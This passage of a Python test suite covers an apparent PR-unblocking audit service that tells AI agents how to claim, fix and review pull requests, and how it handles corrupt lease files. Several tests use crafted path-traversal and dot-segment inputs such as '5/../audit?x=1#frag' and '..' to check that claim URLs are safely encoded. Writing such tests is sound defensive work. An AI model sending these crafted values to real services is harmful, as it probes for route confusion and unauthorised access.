    monkeypatch.setattr(unblock, "tracked", lambda _out: {
        url: {"repo": "acme/demo", "number": "<number>", "author": GROK, "model": "m", "source": "pack_loop"}})
    listed = unblock.listing(tmp_path, "https://audit.example",
                             view=lambda _u: {**_red(), "headRefName": "fix/x"}, now=NOW)
    told = listed["items"][0]["steps"][0]
    assert "/audit/work/unblock/acme%2Fdemo/<number>/claim" in told
    assert "%3Cnumber%3E" not in told

    other = unblock.steps("https://audit.example", {
        "repo": "<repo>", "number": "5/../audit?x=1#frag", "url": url, "branch": "fix/x", "state": "red"})[0]
    assert "/audit/work/unblock/<repo>/5%2F..%2Faudit%3Fx%3D1%23frag/claim" in other
    assert "%3Crepo%3E" not in other and "?x=1" not in other and "#frag" not in other
    plain = unblock.steps("https://audit.example", {
        "repo": "<repo>", "number": 3, "url": url, "branch": "fix/x", "state": "red"})[0]
    assert "/audit/work/unblock/<repo>/3/claim" in plain and "%3Crepo%3E" not in plain


def test_the_steps_start_from_origin_and_record_a_review_after_the_push() -> None:
    item = {"repo": "demo", "number": 3, "url": _url(3), "branch": "fix/x", "state": "review"}
    s = unblock.steps("https://a", item)
    assert "git worktree add -B fix/x ../demo-pr3 origin/fix/x" in s[1]
    assert "pre-merge-review" not in s[2] and "pre-merge-review" in s[4] and s[4].index("push") < s[4].index("record")
    assert "pre-merge-review" not in " ".join(unblock.steps("https://a", {**item, "state": "red"}))
    assert "pre-merge-review head=$(git rev-parse HEAD) " in s[4]  # the commit reviewed, not the PR's latest
    # the comment exactly as told must be one the check accepts, or a clean review never turns the status green
    body = s[4].split('--body "', 1)[1].split('"`', 1)[0].replace("$(git rev-parse HEAD)", "a" * 40)
    assert pre_merge_review.MARKER_RE.match(body)
    text = unblock.instructions("https://a")["prompt"]
    assert "`mine` is false" in text
    # a PR the session pushed review fixes to stays on its list: without this it reviews its own fixes next
    assert "those wait for a second reviewer, so don't take them again" in text


def test_a_state_other_than_red_conflict_or_review_still_names_the_marker() -> None:
    """work_step falls back to the combined text, which includes the review, for any other state. The push
    step must still tell the agent to record the marker, or that review never lands on the head.

    The old ternary was ``A if state == "review" else ("" if item else C)``: a real item whose state was
    new, None, pending or anything else got the review in the work step and an empty after_push. red and
    conflict omit the marker; a review says Then; the item-less template says If you reviewed it.
    """
    item = {"repo": "demo", "number": 3, "url": _url(3), "branch": "fix/x", "state": "review"}

    def push(state: object) -> str:
        return unblock.steps("https://a", {**item, "state": state})[4]

    for state in ("new", None, "pending", "green"):
        steps = unblock.steps("https://a", {**item, "state": state})
        step = steps[4]
        assert "Do what its state asks" in steps[2] and "pre-merge-review" not in steps[2]
        assert "If you reviewed it, " in step and "pre-merge-review" in step, state
        assert " Then " not in step
        assert step.index("push") < step.index("If you reviewed it") < step.index("pre-merge-review")
        body = step.split('--body "', 1)[1].split('"`', 1)[0].replace("$(git rev-parse HEAD)", "a" * 40)
        assert pre_merge_review.MARKER_RE.match(body)

    assert "pre-merge-review" not in push("red") and "pre-merge-review" not in push("conflict")
    review = push("review")
    assert review.index("push") < review.index(" Then ") < review.index("pre-merge-review")
    assert "If you reviewed it" not in review
    bare = unblock.steps("https://a")[4]
    assert "If you reviewed it, " in bare and "pre-merge-review" in bare


def test_an_outside_models_review_runs_in_the_fix_loop_on_that_model(tmp_path: Path, monkeypatch) -> None:
    from auditor import fix_loop

    seen: dict = {}
    monkeypatch.setattr(pack_loop, "branch_worktree", lambda checkout, branch: tmp_path)
    monkeypatch.setattr(fix_loop, "run_review", lambda **kw: seen.update(kw) or {"result": "RESULT: reviewed 0 findings"})
    r = pack_loop.CiResult(url=_url(3), pack_id="p", repo="demo", state="review")
    r = pack_loop.fix_pr(r, {"branch": "fix/x", "checkout": str(tmp_path), "reviews": 1}, {}, binary="c", budget_usd=1,
                         model="gemini/gemini-4-neon", max_fixes=3)
    assert r.action == "review" and r.result_line.startswith("RESULT: reviewed") and not r.error
    assert (seen["model"], seen["agent"], seen["pr_url"]) == ("gemini/gemini-4-neon", "fix-loop:gemini-4-neon", _url(3))
    assert hasattr(seen["fetch_lock"], "__enter__")  # its fetch of dev runs under the checkout's git lock


def test_read_map_distinguishes_missing_from_unreadable_or_corrupt(tmp_path: Path) -> None:
    missing = tmp_path / "missing.json"
    assert pr_lease.read_map(missing) == {}

    corrupt = tmp_path / "corrupt.json"
    corrupt.write_text('{"u/1": {"agent":', encoding="utf-8")
    with pytest.raises(ValueError):
        pr_lease.read_map(corrupt)

    non_dict_root = tmp_path / "list.json"
    non_dict_root.write_text("[]", encoding="utf-8")
    with pytest.raises(ValueError):
        pr_lease.read_map(non_dict_root)

    non_dict_entry = tmp_path / "bad_entry.json"
    non_dict_entry.write_text('{"u/1": "not-a-dict"}', encoding="utf-8")
    with pytest.raises(ValueError):
        pr_lease.read_map(non_dict_entry)

    unreadable = tmp_path / "dir.json"
    unreadable.mkdir()  # IsADirectoryError on read, even as root
    with pytest.raises(OSError):
        pr_lease.read_map(unreadable)


def test_corrupt_or_unreadable_lease_file_is_not_overwritten_on_claim_or_release(
    prs: Path, monkeypatch: pytest.MonkeyPatch,
) -> None:
    lease_file = prs / pr_lease.REPORT_DIR / pr_lease.LEASE_NAME
    lease_file.parent.mkdir(parents=True, exist_ok=True)
    grok = agent_tokens.add(GROK, "work")

    # Partial/corrupt JSON must not be treated as empty or overwritten via claim/release or the API route.
    corrupt = '{"https://github.com/acme/demo/pull/2": {"agent":'
    lease_file.write_text(corrupt, encoding="utf-8")
    with pytest.raises(ValueError):
        pr_lease.leases(prs)
    with pytest.raises(ValueError):
        pr_lease.claim(prs, _url(2), GROK)
    with pytest.raises(ValueError):
        pr_lease.release(prs, _url(2), GROK, "tok")
    assert lease_file.read_text(encoding="utf-8") == corrupt

    _client(prs, monkeypatch)
    monkeypatch.setattr(unblock, "gh_view", _view())
    with TestClient(audit_api.app, raise_server_exceptions=False) as c:
        r = c.post("/audit/work/unblock/demo/2/claim", headers={"X-API-Token": grok})
        assert r.status_code == 500
    assert lease_file.read_text(encoding="utf-8") == corrupt

    # Non-dict entries must not be silently dropped on write-back either.
    with_scalar = json.dumps({
        _url(1): {"agent": HAIKU, "at": NOW.isoformat(timespec="seconds"),
                  "until": (NOW + timedelta(hours=1)).isoformat(timespec="seconds"), "token": "t1"},
        "extra": "scalar",
    })
    lease_file.write_text(with_scalar, encoding="utf-8")
    with pytest.raises(ValueError):
        pr_lease.claim(prs, _url(2), GROK, now=NOW)
    with pytest.raises(ValueError):
        pr_lease.release(prs, _url(1), HAIKU, "t1")
    assert lease_file.read_text(encoding="utf-8") == with_scalar

    # Unreadable lease file (OSError other than FileNotFoundError) must raise rather than return {}.
    lease_file.unlink()
    lease_file.mkdir()
    with pytest.raises(OSError):
        pr_lease.leases(prs)
    with pytest.raises(OSError):
        pr_lease.claim(prs, _url(2), GROK)
    with pytest.raises(OSError):
        pr_lease.release(prs, _url(2), GROK, "tok")


def test_corrupt_unblock_cache_refreshes_while_corrupt_done_file_raises(prs: Path) -> None:
    cache_file = prs / pack_loop.REPORT_DIR / unblock.CACHE_NAME
    cache_file.write_text("{corrupt", encoding="utf-8")
    items = unblock.selection(prs, view=_view(), now=NOW)
    assert {i["number"] for i in items} == {1, 2, 3}

    done_file = prs / pack_loop.REPORT_DIR / unblock.DONE_NAME
    done_file.write_text("{corrupt", encoding="utf-8")
    with pytest.raises(ValueError):
        unblock.selection(prs, view=_view(), now=NOW)
    assert done_file.read_text(encoding="utf-8") == "{corrupt"


def test_claim_urls_encode_brackets_and_drop_dot_segment_repos(prs: Path, monkeypatch) -> None:
    """A repo name from pack_loop/prs.json is copied into the claim URL the unblock route tells an agent to curl.

    ``<`` and ``>`` must be percent-encoded (they are not legal in a path), and ``.`` / ``..`` must not be handed
    out: quoting leaves a dot-segment, which a client normalises onto another route.
    """
    raw = json.loads((prs / "pack_loop" / "prs.json").read_text())
    for number, repo in ((11, "a<b>"), (12, ".."), (13, ".")):
        raw[_url(number)] = {"pack_id": f"p-{number}", "repo": repo, "checkout": "/x", "branch": f"fix/p{number}",
                             "model": "claude-haiku-5-5", "fixes": 0, "state": "", "needs_human": False}
    (prs / "pack_loop" / "prs.json").write_text(json.dumps(raw))
    views = {**VIEWS, 11: _red(), 12: _red(), 13: _red()}
    for number in (11, 12, 13):
        views[number].setdefault("headRefName", f"fix/pr-{number}")

    with _api(prs, monkeypatch) as c:
        monkeypatch.setattr(unblock, "gh_view", lambda url: views[int(url.rsplit("/", 1)[1])])
        j = c.get("/audit/work/unblock").json()

    by_repo = {i["repo"]: i for i in j["items"]}
    assert "." not in by_repo and ".." not in by_repo
    assert "/audit/work/unblock/../" not in json.dumps(j) and "/audit/work/unblock/./" not in json.dumps(j)
    claim = next(s for s in by_repo["a<b>"]["steps"] if "/claim" in s)
    assert "/audit/work/unblock/a%3Cb%3E/11/claim" in claim
    assert "/audit/work/unblock/a<b>" not in claim
    demo = next(i for i in j["items"] if i["repo"] == "demo" and i["number"] == 1)
    assert "/audit/work/unblock/demo/1/claim" in demo["steps"][0]
    for bad in (".", ".."):
        with pytest.raises(ValueError):
            unblock.steps("https://audit.example",
                          {"repo": bad, "number": 1, "url": "u", "branch": "fix/x", "state": "red"})


def test_others_counts_prs_dropped_when_steps_refuse_a_dot_segment_repo(prs: Path, monkeypatch) -> None:
    """A ``.`` or ``..`` repo from pack_loop/prs.json is left off GET /audit/work/unblock (its claim URL would
    normalise onto another route). ``others`` must still count it, or the answer reports fewer hidden items than
    were actually left off the list."""
    raw = json.loads((prs / "pack_loop" / "prs.json").read_text())
    for number, repo in ((12, ".."), (13, ".")):
        raw[_url(number)] = {"pack_id": f"p-{number}", "repo": repo, "checkout": "/x", "branch": f"fix/p{number}",
                             "model": "claude-haiku-5-5", "fixes": 0, "state": "", "needs_human": False}
    (prs / "pack_loop" / "prs.json").write_text(json.dumps(raw))
    views = {**VIEWS, 12: _red(), 13: _red()}
    for number in (12, 13):
        views[number].setdefault("headRefName", f"fix/pr-{number}")

    with _api(prs, monkeypatch) as c:
        monkeypatch.setattr(unblock, "gh_view", lambda url: views[int(url.rsplit("/", 1)[1])])
        j = c.get("/audit/work/unblock").json()

    assert {i["number"] for i in j["items"]} == {1, 2, 3}
    assert "." not in {i["repo"] for i in j["items"]} and ".." not in {i["repo"] for i in j["items"]}
    # selected, then dropped while building steps: hidden, so counted with the omissions
    assert j["others"] == 2


def _mirrors(path: Path, **slugs: str) -> None:
    path.write_text(json.dumps({"mirrors": [{"name": n, "url": f"https://github.com/{s}.git"} for n, s in slugs.items()]}))


def test_tracked_reads_the_mirror_config_once_per_repo_and_again_on_the_next_call(tmp_path: Path, monkeypatch) -> None:
    cfg, reads = tmp_path / "mirrors.yaml", []
    monkeypatch.setattr("conductor.mirrors.mirrors_config_path", lambda path=None: reads.append(1) or cfg)
    _mirrors(cfg, demo=SLUG, other="acme/other")
    for n in range(1, 5):
        for repo in ("demo", "other"):
            opened_prs.register(tmp_path, agent=OPUS, repo=repo, pr=n, head="ab" * 20, pack_backed=False)

    got = unblock.tracked(tmp_path)
    assert list(got) == [f"https://github.com/acme/{r}/pull/{n}" for n in range(1, 5) for r in ("demo", "other")]
    assert len(reads) == 2

    _mirrors(cfg, demo="acme/renamed")  # changed between two calls: the second sees it
    assert list(unblock.tracked(tmp_path)) == [f"https://github.com/acme/renamed/pull/{n}" for n in range(1, 5)]


def test_a_repo_whose_lookup_raises_loses_only_its_own_records(tmp_path: Path, monkeypatch) -> None:
    def slug(repo: str) -> str:
        if repo == "bad":
            raise ValueError("mirrors must be a list of mappings")
        return SLUG

    monkeypatch.setattr("auditor.merge_trust.github_slug", slug)
    for n, repo in enumerate(("demo", "bad", "demo", "bad", "demo"), 1):
        opened_prs.register(tmp_path, agent=OPUS, repo=repo, pr=n, head="ab" * 20, pack_backed=False)
    assert list(unblock.tracked(tmp_path)) == [_url(1), _url(3), _url(5)]
